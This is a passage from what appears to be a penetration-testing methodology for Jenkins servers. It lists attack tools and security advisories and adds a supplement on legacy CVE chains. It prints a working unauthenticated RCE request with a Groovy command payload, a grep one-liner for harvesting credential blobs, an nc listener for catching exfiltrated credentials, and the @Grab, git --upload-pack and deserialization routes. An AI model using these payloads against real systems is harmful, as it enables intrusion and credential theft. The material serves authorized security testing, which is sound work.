- **john / hashcat** — `#jbcrypt:$2a$…` user password hashes, cracked **offline** (observed: john with rockyou).
- **jenkins_offline_decrypt** (python script) — offline vault decryption from master.key + hudson.util.Secret + credentials.xml; alternative public decryptor tools exist with the same input set.
- **grep / strings** — blob harvest over leaked archives (`grep -rE "\{[A-Za-z0-9=+/]{20,}\}" credentials.xml jobs/*/config.xml`).
- **rsync / backup tooling** — how the observed `JENKINS_HOME` archives were obtained (see the rsync unit).
- **PowerShell / cmd via build steps** — Windows controllers where egress filtering kills shells (the observed channel).
- **nc / listener on authorized infra** — catches the outbound credential from the Phase 7.2 form-validation endpoints.

## References

- Jenkins Security Advisory 2024-01-24 (CVE-2024-23897 SECURITY-3314 arbitrary file read via CLI `@file`; CVE-2024-23898 SECURITY-3315; CVE-2024-23899 SECURITY-3319) — https://www.jenkins.io/security/advisory/2024-01-24/
- NVD, CVE-2024-23897 — https://nvd.nist.gov/vuln/detail/CVE-2024-23897
- Jenkins CLI documentation (jnlpJars/jenkins-cli.jar; `-webSocket` default since 2.391, `-http`, `-ssh`) — https://www.jenkins.io/doc/book/managing/cli/
- Jenkins Security Advisory 2026-08-05 (CVE-2026-70426 SECURITY-3911 Remoting/JEP-200 fallback deserialization; CVE-2026-70427/70428 controller file write; CVE-2026-70431/70432 multijob Script-Security bypass) — https://www.jenkins.io/security/advisory/2026-08-05/
- Jenkins Security Advisory 2026-06-24 (CVE-2026-57280/57281 SECURITY-3792/3793 script-security sandbox bypass; CVE-2026-57296 SECURITY-3777 external-workspace-manager file read; SECURITY-3762/3774 credential-leak-via-form-validation) — https://www.jenkins.io/security/advisory/2026-06-24/
- Jenkins Security Advisory 2025-05-14 (CVE-2025-47884 SECURITY-3574 oidc-provider; CVE-2025-47889 SECURITY-3481 wso2id-oauth auth bypass; CVE-2025-47886/47887 vmanager-plugin) — https://www.jenkins.io/security/advisory/2025-05-14/
- Jenkins "Agent → Controller Access Control" / JEP-200 remoting class filter (subsystem background) — https://www.jenkins.io/doc/book/security/controller-isolation/
- Jenkins Script Security Plugin (sandbox + script approval model) — https://www.jenkins.io/doc/book/managing/script-approval/
- Jenkins credential storage / offline-decryption mechanics (master.key → SHA-256 AES key → hudson.util.Secret → confidentiality key; `{AQAAABAAA…}` blob form) — per public decryptor documentation, verified 2026-11-12.

## Supplement 1 — 2026-12-15 (aw-junaid/bug-bounty deltas, additions-only)

Source: aw-junaid/bug-bounty Jenkins methodology + cheatsheet, rewritten (MIT; accessed 2026-12-15; every CVE re-verified against GHSA/jenkins.io advisory records). Diff verdict: the source's core — script-console RCE, `/scriptText`, the credential-vault file set and its AES mechanics, the authorization-strategy misconfiguration, and the `descriptorByName` form-validation shape — maps to Phases 3–5 and 7.2 and is skipped as already covered. Surviving deltas: the pre-2019 legacy era this page never carried, the build-log secret mine, and two Metasploit rows. Several of the source's version gates are wrong; the gates below are the advisories', not the source's.

### The legacy pre-auth chain (weekly ≤ 2.153 / LTS ≤ 2.138.3)

Phase 2 anchors unauthenticated access at CVE-2024-23897; a pre-2019 banner instead pays out on a two-bug chain, both halves KEV-listed with public exploits:

- **CVE-2018-1000861** (SECURITY-595, advisory 2018-12-05, CVSS 9.8) — the Stapler web framework's dynamic dispatch lets an unauthenticated caller invoke public methods on Java objects through crafted URLs that were never meant to be reachable that way. It is the unauth gateway, not RCE by itself. Weekly ≤ 2.153 (fixed 2.154), LTS ≤ 2.138.3 (fixed 2.138.4). Tell: an unauthenticated GET to `/securityRealm/user/admin/search/index?q=a` that returns user data instead of a login redirect.
- **CVE-2019-1003029 / CVE-2019-1003030** (advisory 2019-03-06) — sandbox bypasses in script-security < 1.54 (fixed 1.54; reachable with only `Overall/Read` through the `SecureGroovyScript` form-validation path) and Pipeline: Groovy ≤ 2.63. Chained with CVE-2018-1000861, the script-security half is **unauthenticated RCE** on the combined window: `POST /securityRealm/user/<user>/descriptorByName/org.jenkinsci.plugins.scriptsecurity.sandbox.groovy.SecureGroovyScript/checkScript` with `sandbox=true&value=class x { x() { "id".execute() } }` — the same descriptor shape Phase 7.2 generalizes for the current-year credential-leak class. A banner in both windows is a walk-in Critical; public chain writeups exist (packetstorm). One request is the PoC; a time-delay payload beats a command for the first probe.

### Compile-phase sandbox bypass — the `@Grab` family (advisory 2019-01-08, SECURITY-1266)

**CVE-2019-1003000 / -1003001 / -1003002** — one advisory, three CVEs filed across the pipeline plugins and script-security (GHSA-mapped gate: script-security ≤ 1.49, fixed 1.50). Mechanism: the sandbox screened runtime behavior but not the script *compilation* phase — Groovy AST-transforming annotations execute at compile time, outside the sandbox, and `@Grab('group:artifact:version')` is the classic gadget because it fetches and runs an attacker-chosen dependency at compile. Reachable by `Overall/Read` users through the **pipeline validation REST APIs**, and by anyone who controls a `Jenkinsfile` or shared-library source in SCM. Treat this as the ancestor of Phase 7.1's current-year bypasses — the same design flaw, re-fixed repeatedly — and on an ancient banner it is the shortest authenticated route to controller code execution short of `/script`.

### Git-client argument injection (CVE-2019-10392)

git-client ≤ 2.8.4 (fixed 2.8.5; advisory 2019-09-12, SECURITY-1534, CVSS 8.8, CWE-78): the repository URL is passed to `git ls-remote` without sanitizing option-like content, so a `Job/Configure` user who embeds git options in a job's repository URL (the public PoC shape carries an `--upload-pack=<command>` argument inside the URL) gets OS command execution at build-fetch time. Same privilege gate as Phase 3, different sink — read the `git-client` version out of `/pluginManager/api/json` before claiming it. The source's "git plugin < 3.12.0 / branch-name injection" framing does not match the advisory and is refused.

### CLI Java deserialization (CVE-2015-8103)

Ancient banners — weekly before 1.638, LTS before 1.625.2 (fixed 1.638 / 1.625.2; advisory 2015-11-11, CVSS 9.8): the Jenkins CLI channel deserialized unauthenticated serialized Java objects with commons-collections on the classpath; the ysoserial CommonsCollections gadget line is the standard payload (see [[java-deserialization]]). This pre-dates the entire Phase 8 agent→controller trust model — on a 1.6xx banner it is the fastest RCE and needs no account. Confirm the CLI jar is served at `/jnlpJars/` (Phase 1 table) before reporting reachability.

### Build history as a credential mine

Phase 4 treats build console output as your shell; the other half of that surface is the historical logs. Past jobs' `consoleText` and `jobs/*/builds/*/build.xml` carry echoed environment dumps, tokens pasted into commands, and cloud keys that predate current secret masking. With any read primitive (Phase 2 file read, a leaked `JENKINS_HOME` archive, an authenticated listing), walk the most recent build of each job *before* touching the credential vault: secrets recoverable from build history survive credential rotation the vault does not, so it is both the cheaper find and the more durable one. pwn_jenkins (gquere/pwn_jenkins) ships a dump-builds script for exactly this walk — its offline-decrypt component is already Appendix A's `jenkins_offline_decrypt`.

### Metasploit rows (verified against the framework repo)

- `exploit/multi/http/jenkins_script_console` — automates Phase 4 given credentials.
- `exploit/multi/http/jenkins_metaprogramming` — the CVE-2019-1003000 family chain.
